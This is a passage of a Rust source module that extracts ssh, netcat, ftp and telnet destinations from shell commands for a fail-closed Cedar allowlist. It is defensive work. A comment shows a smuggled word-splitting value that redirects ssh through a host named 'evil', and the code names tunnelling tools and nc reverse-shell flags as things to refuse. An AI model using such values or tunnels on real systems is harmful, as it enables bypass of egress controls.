//! Structured remote-connection destination extraction from a shell command
//! for the Cedar request context.
//!
//! The third sibling of [`crate::egress`] (HTTP) and
//! [`crate::transfer`] (SSH-family data transfer), covering the programs
//! that are neither: `ssh` (remote execution and port forwarding), `nc`/`ncat`/
//! `netcat` (raw TCP), and cleartext connection clients. The bounded legacy
//! grammars also cover one-shot TFTP transfers. Their direction evidence feeds
//! the common destination observation without adding transfer-record fields.
//!
//! It also carries a second, non-resolving class: the tunnel and relay tooling
//! (`socat`, `ngrok`, `cloudflared`, `chisel`, `autossh`, `frpc`/`frps`) whose
//! peer is real but not nameable from argv. Those emit presence only — see
//! [`RECOGNITION_ONLY_PROGRAMS`] for why, and for the dial-outbound test that
//! decides which invocations count.
//!
//! # Why this is a separate type
//!
//! [`crate::transfer::TransferContext`] cannot host these programs:
//! its target requires `is_upload`, and it is only constructible when the
//! direction is provable. `ssh host cmd` is remote
//! execution, `nc host port` is a bidirectional stream, and `ftp`/`telnet` are
//! interactive — none has a direction, so every invocation would degrade to
//! unresolved and no host would ever be emitted.
//!
//! # Tunnels are the reason this module exists
//!
//! `ssh -L 8080:db.internal:5432 bastion` reaches TWO hosts: the ssh host and
//! the forwarded endpoint. Emitting only the ssh host would let a rule that
//! allowlists `bastion` authorize an arbitrary pivot into any internal host —
//! worse than the blanket program-presence rule this work replaces. So a
//! forwarding request is only ever resolved when exactly one `-L`/`-R`/`-W`
//! names a concrete `host:port`; every other forwarding shape (`-D` SOCKS,
//! `-w` tun, a unix-socket forward, two `-L`s) forces Unresolved, because those
//! have no single destination to allowlist.
//!
//! # Fail-closed discipline
//!
//! As in the sibling modules, the internal [`ConnectOutcome`] makes
//! "unresolved ⇒ no host" a type-level fact. Anything that could redirect the
//! connection forces Unresolved rather than reporting the parsed token:
//! `-J`/`-F`/`-o <destination-affecting>`/`-S` for ssh, `-x` for nc, a dynamic
//! token in a positional OR a flag-value slot, and any flag the per-program
//! table does not recognize. A dynamic token in a value slot is refused here
//! deliberately — word-splitting lets one expansion carry a whole flag+value
//! pair (`X='k -o ProxyJump=evil'; ssh -i $X h`), the dynamic flag-value bypass class.
//!
//! Note the recognized program set is disjoint from every sibling recognizer's,
//! which is what lets `parse` run at most one observer per invocation.
//! There are six of them now, not the two this note originally named; the
//! invariant is enforced by `shell::parse::tests::recognizer_program_sets_are_pairwise_disjoint`
//! rather than by review.

use crate::egress::InvocationArg;
use sondera_shell::url_parse::parse_url;

mod legacy_clients;

/// Effective port for an `ssh` connection with no explicit `-p`.
const SSH_DEFAULT_PORT: i64 = 22;
/// Effective port for a `telnet` session with no port operand.
const TELNET_DEFAULT_PORT: i64 = 23;
/// Effective port for an `ftp` session with no port operand.
const FTP_DEFAULT_PORT: i64 = 21;

/// Structured remote-connection destination for the Cedar request context,
/// serialized as its `ConnectContext` record.
#[derive(Debug, Clone, PartialEq, Eq)]
pub(crate) struct ConnectContext {
    outcome: ConnectOutcome,
    /// The finalized `context.destination` observation, baked in at
    /// `finalize`. Carries the tunnel suppression already applied, so
    /// `destination_observation` is a thin read and never re-derives from
    /// `outcome` (which folds `target_conflict`).
    destination: crate::destination::DestinationObservation,
}

/// Internal outcome of the connection observation.
#[derive(Debug, Clone, PartialEq, Eq)]
enum ConnectOutcome {
    /// Exactly one clear endpoint from a single recognized client, with any
    /// forwarding request fully pinned down. The only variant carrying a host.
    Resolved(ConnectTarget),
    /// No single clear endpoint. `client_seen` is true when a recognized client
    /// was observed on a completed parse with a host-shaped or unreadable
    /// operand but the endpoint was unresolvable; false for listeners, unix
    /// sockets, non-connect commands, and incomplete parses. Surfaced as Cedar
    /// `connect_client_seen`.
    Unresolved { client_seen: bool },
}

impl ConnectContext {
    /// The recorded, Cedar-shaped form. The unresolved outcome emits empty/zero
    /// target fields — so
    /// `host == ""` whenever `ok == false`, which the fail-closed authoring
    /// recipe depends on.
    ///
    /// `is_tunnel` is likewise false when `!ok`, even for an invocation that
    /// *was* a tunnel (`ssh -D 1080 h`): an unpinnable forward is refused as a
    /// whole, so the record reports no target rather than a partial one. That
    /// loses no enforcement — `ok == false` with `connect_client_seen == true`
    /// is already the state a fail-closed allowlist denies.
    pub(crate) fn to_record(&self) -> crate::facts::ShellConnectFacts {
        match &self.outcome {
            ConnectOutcome::Resolved(t) => crate::facts::ShellConnectFacts {
                ok: true,
                host: t.host.clone(),
                port: t.port,
                is_remote_exec: t.is_remote_exec,
                is_tunnel: t.forward.is_some(),
                forward_host: t
                    .forward
                    .as_ref()
                    .map(|f| f.host.clone())
                    .unwrap_or_default(),
                forward_port: t.forward.as_ref().map_or(0, |f| f.port),
                connect_client_seen: true,
            },
            ConnectOutcome::Unresolved { client_seen } => crate::facts::ShellConnectFacts {
                ok: false,
                host: String::new(),
                port: 0,
                is_remote_exec: false,
                is_tunnel: false,
                forward_host: String::new(),
                forward_port: 0,
                connect_client_seen: *client_seen,
            },
        }
    }

    /// Project this family into the unified destination model. A tunnel has a
    /// second endpoint and therefore cannot name one common URI.
    ///
    /// PURE IDENTITY: the finalized read of the embedded
    /// [`DestinationAccumulator`], not derived from `outcome`, so it never
    /// consults `target_conflict`. The tunnel suppression (`Resolved`
    /// with `forward.is_some()` → `unresolved(is_remote_exec)`) is applied at
    /// `finalize` time via `saw_forward`, so a forwarded connection — even one
    /// paired with a plain connection to the same host — is never one clear
    /// destination here.
    ///
    /// [`DestinationAccumulator`]: crate::destination::DestinationAccumulator
    pub(crate) fn destination_observation(&self) -> crate::destination::DestinationObservation {
        self.destination.clone()
    }
}

/// The canonical identity of an already-resolved connect target (the near-side
/// endpoint; a forward's far side is suppressed rather than resolved).
fn connect_target_id(t: &ConnectTarget) -> crate::destination::DestinationId {
    crate::destination::DestinationId::endpoint(&t.scheme, &t.host, t.port, t.default_port)
}

/// A single resolved connection endpoint.
#[derive(Debug, Clone, PartialEq, Eq)]
struct ConnectTarget {
    scheme: String,
    default_port: Option<i64>,
    host: String,
    port: i64,
    /// True when a supported remote-shell client was given a command operand.
    /// The remote command string is deliberately NOT re-parsed (see `parse`
    /// wrappers), so this flag is the only signal that one was supplied.
    is_remote_exec: bool,
    /// `Some` only when exactly one `-L`/`-R`/`-W` named a concrete `host:port`.
    /// Any other forwarding shape forces the whole outcome to Unresolved, so
    /// `forward.is_some()` is exactly the Cedar `is_tunnel`.
    forward: Option<ForwardEndpoint>,
}

/// A forwarded endpoint parsed out of an ssh port-forwarding spec.
#[derive(Debug, Clone, PartialEq, Eq)]
struct ForwardEndpoint {
    host: String,
    port: i64,
}

/// Accumulates connection observations across an entire shell parse — every
/// recognized client invocation, including those nested in `bash -c`, `eval`,
/// and command substitutions.
#[derive(Debug, Default, Clone, PartialEq, Eq)]
pub(crate) struct ConnectAccumulator {
    /// Identity source of truth: `finish_*` folds one
    /// [`DestinationObservation`] per host-shaped invocation — `Resolved` (the
    /// near-side endpoint, including a tunnel's) for a single clear endpoint,
    /// else `Unresolved`. Replaces the old `remote_invocations`/
    /// `remote_candidates` counters, so same-identity repeats converge (`ssh h
    /// uptime && ssh h date` resolves). Listeners, unix sockets, and non-
    /// host-shaped invocations fold nothing.
    ///
    /// [`DestinationObservation`]: crate::destination::DestinationObservation
    destinations: crate::destination::DestinationAccumulator,
    /// The first resolved target, first-wins. Identity lives in `destinations`;
    /// this carries the record fields (host/port/is_remote_exec/forward).
    target: Option<ConnectTarget>,
    /// A later resolved invocation agreed on near-side identity but differs from
    /// `target` in a record-distinguishing field (`is_remote_exec` or the
    /// `forward` endpoint), so the family record cannot describe both and must
    /// fail closed. Not part of `DestinationId`; not consulted by
    /// `destination_observation`.
    target_conflict: bool,
    /// Any resolved invocation pinned a port-forward (`-L`/`-R`/`-W host:port`).
    /// A forward reaches a SECOND host, so `context.destination` is suppressed
    /// whenever this is set — even when the resolved near side is one clear host
    /// and even for a plain+tunnel command to that host. The family record still
    /// resolves the near side (`is_tunnel == true`); this only gates the unified
    /// destination projection (the tunnel arm).
    saw_forward: bool,
}

impl ConnectAccumulator {
    /// Fold a nested re-parse (`bash -c`, `eval`) into this accumulator:
    /// identity delegates to [`DestinationAccumulator::merge`], `target_conflict`
    /// and `saw_forward` OR (plus a cross-boundary same-identity /
    /// different-record-field check so a nested repeat cannot fail open where the
    /// flat form fails closed), and the first target wins.
    ///
    /// [`DestinationAccumulator::merge`]: crate::destination::DestinationAccumulator::merge
    pub(crate) fn merge(&mut self, other: ConnectAccumulator) {
        self.destinations.merge(other.destinations);
        self.target_conflict |= other.target_conflict;
        self.saw_forward |= other.saw_forward;
        if let (Some(existing), Some(incoming)) = (&self.target, &other.target)
            && connect_target_id(existing) == connect_target_id(incoming)
            && (existing.is_remote_exec != incoming.is_remote_exec
                || existing.forward != incoming.forward)
        {
            self.target_conflict = true;
        }
        if self.target.is_none() {
            self.target = other.target;
        }
    }

    /// Collapse to the public [`ConnectContext`]. `parse_complete` folds in the
    /// shell parse's completeness — a truncated/oversized/syntax-error parse
    /// forces Unresolved and suppresses `client_seen`, mirroring
    /// [`crate::transfer::TransferAccumulator::finalize`].
    pub(crate) fn finalize(&self, parse_complete: bool) -> ConnectContext {
        let resolved_obs = self.destinations.finalize(parse_complete);
        let resolved = matches!(
            resolved_obs,
            crate::destination::DestinationObservation::Resolved { .. }
        ) && !self.target_conflict;
        let client_seen = !matches!(
            resolved_obs,
            crate::destination::DestinationObservation::Absent
        );
        // `context.destination`: a forwarded connection reaches a second host, so
        // it is never one clear destination even when the family record resolves
        // the near side. Suppress here on `saw_forward` (the
        // tunnel arm), preserving `unresolved(is_remote_exec)`.
        let destination = match resolved_obs {
            crate::destination::DestinationObservation::Resolved { data_outbound, .. }
                if self.saw_forward =>
            {
                crate::destination::DestinationObservation::unresolved(data_outbound)
            }
            other => other,
        };
        let outcome = match (resolved, &self.target) {
            (true, Some(t)) => ConnectOutcome::Resolved(t.clone()),
            _ => ConnectOutcome::Unresolved { client_seen },
        };
        ConnectContext {
            outcome,
            destination,
        }
    }
}

/// Fold one seen-but-unresolvable connect invocation, byte-identically
/// `Unresolved` with `client_seen == true` and `data_outbound == false`.
fn observe_unresolved(acc: &mut ConnectAccumulator) {
    acc.destinations
        .observe(crate::destination::DestinationObservation::unresolved(
            false,
        ));
}

/// True for the recognized remote-connection programs. The shell parser gates
/// the (allocating) ordered-view construction on this before calling
/// [`observe_invocation`].
///
/// `prog` arrives via `shell::parse::normalize_program` (basename + lowercase +
/// one `.exe` strip), or as the program a release-asset name runs. A local
/// `const`-style match rather than a registry lookup: the tool registry holds
/// model-facing tools, not shell programs.
///
/// Two classes are accepted: [`RESOLVING_PROGRAMS`], which resolve a
/// destination, and [`RECOGNITION_ONLY_PROGRAMS`], which never do.
///
/// The gate is defined *from* those slices rather than restating them, so the
/// set the tests sweep is the set the gate accepts and not a copy that can drift
/// away from it.
pub(crate) fn is_connect_program(prog: &str) -> bool {
    RESOLVING_PROGRAMS.contains(&prog) || is_recognition_only_program(prog)
}

/// The clients whose destination the parser extracts.
pub(crate) const RESOLVING_PROGRAMS: &[&str] = &[
    "ssh", "nc", "ncat", "netcat", "ftp", "telnet", "tftp", "rsh", "rlogin",
];

/// Observe one already-resolved (post-wrapper) shell invocation. `args` is the
/// invocation's ordered argument list (excluding the program word).
/// Non-connect programs are ignored.
///
/// NOTE the trailing `_ => {}`: a program added to [`is_connect_program`] but
/// not to this dispatch compiles clean and is silently inert. The
/// `every_recognized_program_is_dispatched` test is what fails instead.
pub(crate) fn observe_invocation(prog: &str, args: &[InvocationArg], acc: &mut ConnectAccumulator) {
    match prog {
        "ssh" => observe_ssh(args, acc),
        "nc" | "ncat" | "netcat" => observe_nc(args, acc),
        "ftp" => observe_host_port_client(args, acc, Client::Ftp),
        "telnet" => observe_host_port_client(args, acc, Client::Telnet),
        "tftp" => legacy_clients::observe_tftp(args, acc),
        "rsh" => legacy_clients::observe_remote(args, acc, legacy_clients::RemoteClient::Shell),
        "rlogin" => legacy_clients::observe_remote(args, acc, legacy_clients::RemoteClient::Login),
        _ => observe_recognition_only(prog, args, acc),
    }
}

// ─────────────────────────────────────────────────────
// shared scan state
// ─────────────────────────────────────────────────────

/// Per-invocation working state, folded into the accumulator by the per-program
/// finalizers.
#[derive(Default)]
struct InvocationScan {
    /// Host-shaped positionals in command order. `ssh` takes the first as its
    /// destination; `nc`/`ftp`/`telnet` take the first as host and an optional
    /// second as the port.
    positionals: Vec<String>,
    /// Port from an explicit flag (`ssh -p`, `ftp -P`).
    explicit_port: Option<i64>,
    /// Port written into a URL operand (`ssh://h:2222`).
    spec_port: Option<i64>,
    /// One entry per forwarding request seen. `None` means the request had no
    /// single nameable endpoint (`-D`, `-w`, a unix-socket forward), which
    /// forces Unresolved just as two entries would.
    forwards: Vec<Option<ForwardEndpoint>>,
    /// `ssh` was given a command operand after the destination.
    remote_command: bool,
    /// `nc -l`: a listener has no destination at all.
    listener: bool,
    /// `nc -U`: a unix-domain socket has no host.
    unix_socket: bool,
    saw_dynamic_spec: bool,
    saw_conn_override: bool,
    saw_unresolvable: bool,
}

/// Which host-then-port grammar is being parsed.
#[derive(Clone, Copy, PartialEq, Eq)]
enum Client {
    Ftp,
    Telnet,
}

impl Client {
    fn default_port(self) -> i64 {
        match self {
            Client::Ftp => FTP_DEFAULT_PORT,
            Client::Telnet => TELNET_DEFAULT_PORT,
        }
    }

    /// URL schemes that address this client's destination. Anything else
    /// spelled with `://` is refused rather than guessed — notably BSD `ftp`
    /// accepts `http://` URLs, which are HTTP egress and not this module's
    /// concern, so they must not be reported as an ftp endpoint.
    fn url_scheme(self) -> &'static str {
        match self {
            Client::Ftp => "ftp",
            Client::Telnet => "telnet",
        }
    }
}

/// A flag value: a literal, a dynamic expansion, or absent (trailing flag).
/// A local twin of the sibling modules' helper — each parser keeps its own
/// argument cursor so none can perturb another's flag tables.
enum Value {
    Literal(String),
    Dynamic,
    Missing,
}

/// Read the next arg as a value and advance past it.
fn next_value(args: &[InvocationArg], i: &mut usize) -> Value {
    match args.get(*i) {
        Some(InvocationArg::Literal(v)) => {
            *i += 1;
            Value::Literal(v.clone())
        }
        Some(InvocationArg::Dynamic { .. }) => {
            *i += 1;
            Value::Dynamic
        }
        None => Value::Missing,
    }
}

/// Read a flag's value, preferring an attached form (`-p2222`).
///
/// A `Dynamic` value is recorded as unresolvable rather than discarded: one
/// unquoted expansion can word-split into a whole flag+value pair, so a
/// discarded dynamic value is a live connection-override channel.
fn flag_value(attached: String, args: &[InvocationArg], i: &mut usize) -> Value {
    if attached.is_empty() {
        next_value(args, i)
    } else {
        Value::Literal(attached)
    }
}

/// Apply a value whose content the parser does not need, but whose *readability*
/// it does: a dynamic value could have carried extra words, including a
/// destination override.
fn skip_value(value: &Value, scan: &mut InvocationScan) {
    if matches!(value, Value::Dynamic) {
        scan.saw_dynamic_spec = true;
    }
}

/// Walk a short-option cluster with getopt semantics: `-lp 4444` means
/// `-l -p 4444`. Boolean flags are reported in order via `note_bool`; the first
/// value-taking flag takes the remainder of the cluster (or the next argument)
/// as its value, is dispatched through `apply_value`, and ends the cluster.
///
/// The simpler "a bundle must be all-boolean" rule the sibling
/// [`crate::transfer`] uses is wrong for these grammars: `nc -lp 4444` is
/// the ordinary way to open a listener, and refusing it would make a fail-closed
/// destination allowlist deny a purely local command — the trap the
/// `connect_client_seen` carve-out exists to avoid.
fn walk_cluster(
    tok: &str,
    args: &[InvocationArg],
    i: &mut usize,
    scan: &mut InvocationScan,
    bools: &[char],
    note_bool: fn(char, &mut InvocationScan),
    apply_value: fn(char, Value, &mut InvocationScan),
) {
    *i += 1;
    let cluster: Vec<char> = tok[1..].chars().collect();
    let mut idx = 0;
    while idx < cluster.len() {
        let flag = cluster[idx];
        idx += 1;
        if bools.contains(&flag) {
            note_bool(flag, scan);
            continue;
        }
        let attached: String = cluster[idx..].iter().collect();
        let value = flag_value(attached, args, i);
        apply_value(flag, value, scan);
        return;
    }
}

/// No-op `note_bool` for grammars whose booleans carry no state.
fn ignore_bool(_flag: char, _scan: &mut InvocationScan) {}

fn parse_port(value: &Value) -> Option<i64> {
    match value {
        Value::Literal(v) => v.parse::<i64>().ok().and_then(destination_port),
        _ => None,
    }
}

/// Accept only a usable destination service port. Source, bind, and listen ports
/// deliberately do not pass through this validator.
fn destination_port(port: i64) -> Option<i64> {
    (1..=65_535).contains(&port).then_some(port)
}

/// Read a port operand. A range or list (`nc -z h 20-30`, `h 80,443`) names no
/// single port, so it is refused rather than approximated.
fn parse_port_operand(tok: &str) -> Option<i64> {
    if tok.contains('-') || tok.contains(',') {
        return None;
    }
    tok.parse::<i64>().ok().and_then(destination_port)
}

/// Lowercase a host token, keeping bracketed IPv6 brackets (the egress and
/// transfer convention) and stripping any `user@` prefix.
fn normalize_host(tok: &str) -> Option<String> {
    let without_user = match tok.rsplit_once('@') {
        Some((_, host)) => host,
        None => tok,
    };
    if without_user.is_empty() {
        return None;
    }
    Some(without_user.to_ascii_lowercase())
}

// ─────────────────────────────────────────────────────
// ssh
// ─────────────────────────────────────────────────────

/// ssh short flags that take no value (ssh(1)). `-M` (ControlMaster) is a
/// boolean that *establishes* multiplexing rather than redirecting to an
/// existing connection; `-S ctl_path`, which joins one, is an override below.
const SSH_BOOL_SHORTS: &[char] = &[
    '4', '6', 'A', 'C', 'G', 'K', 'M', 'N', 'T', 'V', 'X', 'Y', 'a', 'f', 'g', 'k', 'n', 'q', 's',
    't', 'v', 'x', 'y',
];

/// ssh short flags whose value only needs reading past so it is not mistaken
/// for the destination host: `-B bind_interface`, `-b bind_address`,
/// `-c cipher`, `-E log_file`, `-e escape_char`, `-I pkcs11`, `-i identity`,
/// `-l login_name`, `-m mac_spec`, `-O ctl_cmd`, `-Q query`.
///
/// NOTE `-p` (port) and the override flags are handled explicitly before this
/// table. `-b` is a LOCAL bind address, not the destination.
const SSH_SKIP_VALUE_SHORTS: &[char] = &['B', 'E', 'I', 'O', 'Q', 'b', 'c', 'e', 'i', 'l', 'm'];

/// ssh short flags that redirect the connection or replace the transport, and
/// therefore force Unresolved: `-F config`, `-J destination` (ProxyJump),
/// `-S ctl_path` (join an existing multiplexed connection to another host).
/// Each still consumes its value so it cannot surface as a positional.
const SSH_OVERRIDE_SHORTS: &[char] = &['F', 'J', 'S'];

/// ssh_config option names (lowercased) that provably do NOT change where the
/// connection goes. Mirrors `shell::transfer::SSH_BENIGN_OPTIONS`; every other
/// name — including any not heard of — forces Unresolved, since an allowlist of
/// the safe names is the only form of this check that cannot be outrun by a new
/// option.
pub(crate) const SSH_BENIGN_OPTIONS: &[&str] = &[
    "addkeystoagent",
    "batchmode",
    "ciphers",
    "compression",
    "connectionattempts",
    "connecttimeout",
    "fingerprinthash",
    "hostkeyalgorithms",
    "identitiesonly",
    "identityfile",
    "kexalgorithms",
    "loglevel",
    "macs",
    "numberofpasswordprompts",
    "passwordauthentication",
    "preferredauthentications",
    "pubkeyacceptedalgorithms",
    "pubkeyauthentication",
    "serveralivecountmax",
    "serveraliveinterval",
    "stricthostkeychecking",
    "updatehostkeys",
    "userknownhostsfile",
    "verifyhostkeydns",
];

/// True when an ssh option string carries a character that can only be there to
/// hide a second directive behind the first. Mirrors
/// `shell::transfer::ssh_option_is_unreadable`; see that copy for the reasoning
/// and for why this must precede the escape decode.
fn ssh_option_is_unreadable(opt: &str) -> bool {
    opt.chars().any(char::is_control)
}

/// Apply one `-o` ssh option value. Unrecognized or destination-affecting names
/// force Unresolved.
fn apply_ssh_option(value: &Value, scan: &mut InvocationScan) {
    let Value::Literal(opt) = value else {
        // A dynamic or missing option value could be anything, including
        // `HostName=…` or `ProxyCommand=…`.
        scan.saw_conn_override = true;
        return;
    };
    if ssh_option_is_unreadable(opt) {
        scan.saw_conn_override = true;
        return;
    }
    let name = opt
        .split_once('=')
        .map(|(n, _)| n)
        .unwrap_or_else(|| opt.split_whitespace().next().unwrap_or(opt));
    if !SSH_BENIGN_OPTIONS.contains(&name.trim().to_ascii_lowercase().as_str()) {
        scan.saw_conn_override = true;
    }
}

fn observe_ssh(args: &[InvocationArg], acc: &mut ConnectAccumulator) {
    finish_ssh(acc, scan_ssh(args));
}

/// Scan an `ssh` argument list into the per-invocation working state.
///
/// Split out from [`observe_ssh`] so `autossh` — whose argv *is* ssh's — can
/// reuse the grammar without reusing the resolution: it reads only the
/// host-shaped verdict off the returned scan and discards everything else.
fn scan_ssh(args: &[InvocationArg]) -> InvocationScan {
    let mut scan = InvocationScan::default();
    let mut i = 0;
    // Everything after the destination operand is the remote command; ssh does
    // not parse its own flags past that point, and neither may we.
    let mut have_destination = false;
    while i < args.len() {
        match &args[i] {
            InvocationArg::Dynamic { .. } => {
                if have_destination {
                    // A dynamic word inside the remote command tells us nothing
                    // about where the connection goes.
                    scan.remote_command = true;
                } else {
                    scan.saw_dynamic_spec = true;
                }
                i += 1;
            }
            InvocationArg::Literal(tok) => {
                if have_destination {
                    scan.remote_command = true;
                    i += 1;
                } else if tok == "--" {
                    i += 1;
                } else if tok.starts_with('-') && tok.len() > 1 {
                    ssh_flag(tok, args, &mut i, &mut scan);
                } else {
                    push_ssh_destination(tok, &mut scan);
                    have_destination = true;
                    i += 1;
                }
            }
        }
    }
    scan
}

fn ssh_flag(tok: &str, args: &[InvocationArg], i: &mut usize, scan: &mut InvocationScan) {
    // ssh has no long flags; anything spelled `--x` is unrecognized.
    if tok.starts_with("--") {
        scan.saw_unresolvable = true;
        *i += 1;
        return;
    }
    walk_cluster(
        tok,
        args,
        i,
        scan,
        SSH_BOOL_SHORTS,
        ignore_bool,
        apply_ssh_value,
    );
}

fn apply_ssh_value(flag: char, value: Value, scan: &mut InvocationScan) {
    match flag {
        'p' => match parse_port(&value) {
            Some(p) => scan.explicit_port = Some(p),
            // A dynamic or non-numeric port could have carried extra words.
            None => scan.saw_dynamic_spec = true,
        },
        'o' => apply_ssh_option(&value, scan),
        // Local/remote port forwarding: the forwarded endpoint is the
        // policy-relevant destination, not (only) the ssh host.
        'L' | 'R' => scan.forwards.push(parse_forward_spec(&value)),
        // `-W host:port` forwards stdio to exactly one endpoint.
        'W' => scan.forwards.push(parse_stdio_forward(&value)),
        // Dynamic SOCKS (`-D`) and tun forwarding (`-w`) reach an unbounded set
        // of destinations, so there is no endpoint to allowlist.
        'D' | 'w' => {
            skip_value(&value, scan);
            scan.forwards.push(None);
        }
        f if SSH_OVERRIDE_SHORTS.contains(&f) => scan.saw_conn_override = true,
        f if SSH_SKIP_VALUE_SHORTS.contains(&f) => skip_value(&value, scan),
        _ => scan.saw_unresolvable = true,
    }
}

/// Record the ssh destination operand. `ssh://` URIs resolve through the shared
/// URL parser; any other scheme is host-shaped-but-unresolvable rather than a
/// bare hostname.
fn push_ssh_destination(tok: &str, scan: &mut InvocationScan) {
    if tok.contains("://") {
        let url = parse_url(tok);
        if url.ok() && url.scheme().eq_ignore_ascii_case("ssh") && !url.host().is_empty() {
            scan.positionals.push(url.host().to_string());
            if url.has_explicit_zero_port() {
                scan.saw_unresolvable = true;
            } else if url.port() != 0 {
                match destination_port(url.port()) {
                    Some(port) => scan.spec_port = Some(port),
                    None => scan.saw_unresolvable = true,
                }
            }
        } else {
            scan.saw_unresolvable = true;
        }
        return;
    }
    match normalize_host(tok) {
        Some(host) => scan.positionals.push(host),
        None => scan.saw_unresolvable = true,
    }
}

/// Parse `-L`/`-R` forwarding. The endpoint-naming forms are
/// `[bind:]port:host:hostport` (4 fields) and `port:host:hostport` (3 fields).
/// `[bind:]port:remote_socket` names a unix socket, not a host, so it yields
/// `None` and forces Unresolved.
fn parse_forward_spec(value: &Value) -> Option<ForwardEndpoint> {
    let Value::Literal(spec) = value else {
        return None;
    };
    // The forwarded port is always the last field, and a bracketed IPv6 literal
    // closes before it, so splitting the port off from the right is safe.
    let (rest, port_tok) = spec.rsplit_once(':')?;
    // The host is the last field of what remains — but a plain rsplit here would
    // land INSIDE a bracketed IPv6 endpoint (`8080:[::1]:5432` would yield
    // `1]`), so a bracketed literal is taken whole. Brackets are retained, per
    // the egress/transfer host convention.
    let host_tok = if rest.ends_with(']') {
        let open = rest.rfind('[')?;
        // `open == 0` means the bracketed literal is the whole of `rest`, so
        // there was no port field before it — not a valid endpoint spec.
        if open == 0 {
            return None;
        }
        &rest[open..]
    } else {
        // Only two fields total (`port:socket`) means there is no host
        // component, so `?` yields None and the caller fails closed.
        rest.rsplit_once(':')?.1
    };
    let port = port_tok.parse::<i64>().ok().and_then(destination_port)?;
    let host = normalize_host(host_tok)?;
    if host.is_empty() {
        return None;
    }
    Some(ForwardEndpoint { host, port })
}

/// Parse `-W host:port`.
fn parse_stdio_forward(value: &Value) -> Option<ForwardEndpoint> {
    let Value::Literal(spec) = value else {
        return None;
    };
    let (host_tok, port_tok) = spec.rsplit_once(':')?;
    let port = port_tok.parse::<i64>().ok().and_then(destination_port)?;
    let host = normalize_host(host_tok)?;
    Some(ForwardEndpoint { host, port })
}

/// Fold an `ssh` scan into the accumulator.
fn finish_ssh(acc: &mut ConnectAccumulator, scan: InvocationScan) {
    if !invocation_is_host_shaped(&scan) {
        return;
    }
    // Counted from here: fold exactly one observation. Any scan-level
    // ambiguity, or anything but exactly one destination positional, is
    // unresolvable.
    if scan.saw_dynamic_spec
        || scan.saw_conn_override
        || scan.saw_unresolvable
        || scan.positionals.len() != 1
    {
        observe_unresolved(acc);
        return;
    }
    // A forwarding request must name exactly one concrete endpoint, or the
    // command reaches somewhere this record cannot describe.
    let forward = match scan.forwards.len() {
        0 => None,
        1 => match &scan.forwards[0] {
            Some(f) => Some(f.clone()),
            None => {
                observe_unresolved(acc);
                return;
            }
        },
        _ => {
            observe_unresolved(acc);
            return;
        }
    };
    set_target(
        acc,
        ConnectTarget {
            scheme: "ssh".to_string(),
            default_port: Some(SSH_DEFAULT_PORT),
            host: scan.positionals[0].clone(),
            port: scan
                .spec_port
                .or(scan.explicit_port)
                .unwrap_or(SSH_DEFAULT_PORT),
            is_remote_exec: scan.remote_command,
            forward,
        },
    );
}

// ─────────────────────────────────────────────────────
// nc / ncat / netcat
// ─────────────────────────────────────────────────────

/// nc short flags that take no value and mean the same thing across BSD `nc`,
/// `ncat`, and GNU `netcat`. Divergent flags are deliberately absent so they
/// fall through to unresolvable.
const NC_BOOL_SHORTS: &[char] = &[
    '4', '6', 'D', 'F', 'U', 'k', 'l', 'n', 'r', 't', 'u', 'v', 'z',
];

/// nc short flags whose value only needs reading past. `-p` is the SOURCE port
/// and `-s` the SOURCE address — neither is the destination, and reading either
/// as one would be a fail-open.
const NC_SKIP_VALUE_SHORTS: &[char] = &['G', 'O', 'T', 'X', 'i', 'p', 'q', 's', 'w'];

/// `-x proxy_address[:port]` routes the connection through a proxy, so the
/// parsed host is not where the bytes go.
const NC_OVERRIDE_SHORTS: &[char] = &['x'];

fn observe_nc(args: &[InvocationArg], acc: &mut ConnectAccumulator) {
    let mut scan = InvocationScan::default();
    let mut port: Option<i64> = None;
    let mut saw_port_operand = false;
    let mut i = 0;
    while i < args.len() {
        match &args[i] {
            InvocationArg::Dynamic { .. } => {
                scan.saw_dynamic_spec = true;
                i += 1;
            }
            InvocationArg::Literal(tok) => {
                if tok == "--" {
                    i += 1;
                } else if tok.starts_with('-') && tok.len() > 1 {
                    nc_flag(tok, args, &mut i, &mut scan);
                } else if scan.positionals.is_empty() {
                    match normalize_host(tok) {
                        Some(host) => scan.positionals.push(host),
                        None => scan.saw_unresolvable = true,
                    }
                    i += 1;
                } else {
                    // Second operand is the destination port.
                    saw_port_operand = true;
                    match parse_port_operand(tok) {
                        Some(p) if port.is_none() => port = Some(p),
                        // A range/list, or a third operand: no single endpoint.
                        _ => scan.saw_unresolvable = true,
                    }
                    i += 1;
                }
            }
        }
    }
    if scan.listener || scan.unix_socket {
        // A listener has no destination and a unix socket has no host, so
        // neither is something a destination allowlist can speak to. Mirrors the
        // local-copy carve-out in `transfer`.
        return;
    }
    scan.explicit_port = port;
    finish_nc(acc, scan, saw_port_operand);
}

fn nc_flag(tok: &str, args: &[InvocationArg], i: &mut usize, scan: &mut InvocationScan) {
    if tok.starts_with("--") {
        // ncat's long forms are not modelled; refuse rather than guess.
        scan.saw_unresolvable = true;
        *i += 1;
        return;
    }
    walk_cluster(
        tok,
        args,
        i,
        scan,
        NC_BOOL_SHORTS,
        note_nc_bool,
        apply_nc_value,
    );
}

fn apply_nc_value(flag: char, value: Value, scan: &mut InvocationScan) {
    match flag {
        f if NC_OVERRIDE_SHORTS.contains(&f) => scan.saw_conn_override = true,
        f if NC_SKIP_VALUE_SHORTS.contains(&f) => skip_value(&value, scan),
        // `-c`/`-e` differ across builds (BSD `-c` is TLS, ncat's takes a shell
        // command) and are the reverse-shell shapes least worth resolving.
        _ => scan.saw_unresolvable = true,
    }
}

fn note_nc_bool(flag: char, scan: &mut InvocationScan) {
    match flag {
        'l' => scan.listener = true,
        'U' => scan.unix_socket = true,
        _ => {}
    }
}

fn finish_nc(acc: &mut ConnectAccumulator, scan: InvocationScan, saw_port_operand: bool) {
    if !invocation_is_host_shaped(&scan) {
        return;
    }
    // nc has no default port: without a port operand there is no endpoint. Any
    // scan-level ambiguity is likewise unresolvable.
    if scan.saw_dynamic_spec
        || scan.saw_conn_override
        || scan.saw_unresolvable
        || scan.positionals.len() != 1
        || !saw_port_operand
    {
        observe_unresolved(acc);
        return;
    }
    let Some(port) = scan.explicit_port else {
        observe_unresolved(acc);
        return;
    };
    set_target(
        acc,
        ConnectTarget {
            scheme: "tcp".to_string(),
            default_port: None,
            host: scan.positionals[0].clone(),
            port,
            is_remote_exec: false,
            forward: None,
        },
    );
}

// ─────────────────────────────────────────────────────
// ftp / telnet
// ─────────────────────────────────────────────────────

/// ftp short flags that take no value (ftp(1)).
